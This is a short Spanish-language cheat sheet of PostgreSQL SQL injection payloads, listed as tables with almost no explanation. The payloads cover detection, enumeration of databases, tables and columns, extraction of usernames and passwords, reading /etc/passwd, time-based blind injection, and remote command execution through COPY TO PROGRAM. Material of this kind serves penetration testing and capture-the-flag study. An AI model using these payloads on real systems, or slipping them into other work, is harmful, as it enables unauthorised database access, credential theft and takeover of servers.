tags:
  - sqli
  - postgresql
  - database
  - injection

# PostgreSQL SQL Injection

## Detección
~~~
| Comilla simple | `'` |
| Sleep (pg_sleep) | `'; SELECT pg_sleep(5)-- -` |
| OR verdadero | `' OR 1=1-- -` |
| Error | `' AND 1=CAST((SELECT version()) AS int)-- -` |
~~~
## Versión y motor
~~~
| Versión | `' UNION SELECT NULL,version(),NULL-- -` |
| Usuario | `' UNION SELECT NULL,current_user,NULL-- -` |
| DB actual | `' UNION SELECT NULL,current_database(),NULL-- -` |
| Listar DBs | `' UNION SELECT NULL,datname,NULL FROM pg_database-- -` |
~~~
## Enumeración de tablas
~~~
| Tablas public | `' UNION SELECT NULL,string_agg(table_name,','),NULL FROM information_schema.tables WHERE table_schema='public'-- -` |
| Todas las tablas | `' UNION SELECT NULL,string_agg(table_schema||'.'||table_name,','),NULL FROM information_schema.tables WHERE table_schema NOT IN ('pg_catalog','information_schema')-- -` |
~~~

## Enumeración de columnas

 Listar columnas | `' UNION SELECT NULL,string_agg(column_name,','),NULL FROM information_schema.columns WHERE table_name='TABLE_NAME'-- -` |

## Extracción de datos

| Básico | `' UNION SELECT NULL,string_agg(username||':'||password,','),NULL FROM users-- -` |
| Con chr | `' UNION SELECT NULL,string_agg(username||chr(58)||password,chr(10)),NULL FROM users-- -` |

## Lectura de archivos

| pg_read_file | `' UNION SELECT NULL,pg_read_file('/etc/passwd'),NULL-- -` |
| COPY | `'; CREATE TABLE tmp(data text); COPY tmp FROM '/etc/passwd'; SELECT * FROM tmp;-- -` |

## RCE (COPY TO PROGRAM)

| Escribir salida | `'; COPY (SELECT '') TO PROGRAM 'id > /tmp/output';-- -` |
| Leer resultado | `'; CREATE TABLE cmd_out(output text); COPY cmd_out FROM '/tmp/output'; SELECT * FROM cmd_out;-- -` |

## Blind

| Boolean | `' AND (SELECT SUBSTRING(version(),1,1))='P'-- -` |
| Time-based | `' AND (SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END)-- -` |
| Extraer char | `' AND (SELECT CASE WHEN (SUBSTRING(current_database(),1,1)='a') THEN pg_sleep(5) ELSE pg_sleep(0) END)-- -` |
